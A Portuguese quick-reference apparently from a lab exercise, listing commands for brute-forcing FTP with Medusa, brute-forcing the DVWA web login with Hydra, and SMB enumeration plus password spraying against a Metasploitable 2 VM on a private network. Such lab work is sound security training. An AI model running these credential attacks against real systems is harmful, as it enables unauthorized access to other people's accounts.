# Comandos utilizados — referência rápida

Alvo (Metasploitable 2): **192.168.56.101** · Atacante: Kali Linux

## 1. Preparação

```bash
# conectividade
ping -c 3 192.168.56.101

# enumeração de portas e versões
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

## 2. Wordlists

```bash
echo -e 'user\nmsfadmin\nadmin\nroot' > users.txt
echo -e '123456\npassword\nqwerty\nmsfadmin' > pass.txt
echo -e 'user\nmsfadmin\nservice' > smb_users.txt
echo -e 'password\n123456\nWelcome123\nmsfadmin' > senhas_spray.txt
```

## 3. Cenário 1 — FTP (Medusa)

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6

# validação
ftp 192.168.56.101
```

## 4. Cenário 2 — DVWA (formulário web)

```bash
# tentativa com Medusa http (retornou "Invalid method") — documentada como troubleshooting
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6

# caminho correto para formulário web — Hydra
hydra -l admin -P pass.txt 192.168.56.101 http-get-form \
"/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect.:H=Cookie: security=low; PHPSESSID=SEU_PHPSESSID"
```

## 5. Cenário 3 — SMB (enumeração + password spraying)

```bash
# enumeração
enum4linux -a 192.168.56.101 | tee enum4_output.txt
less enum4_output.txt

# password spraying
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50

# validação do acesso
smbclient -L //192.168.56.101 -U msfadmin
```
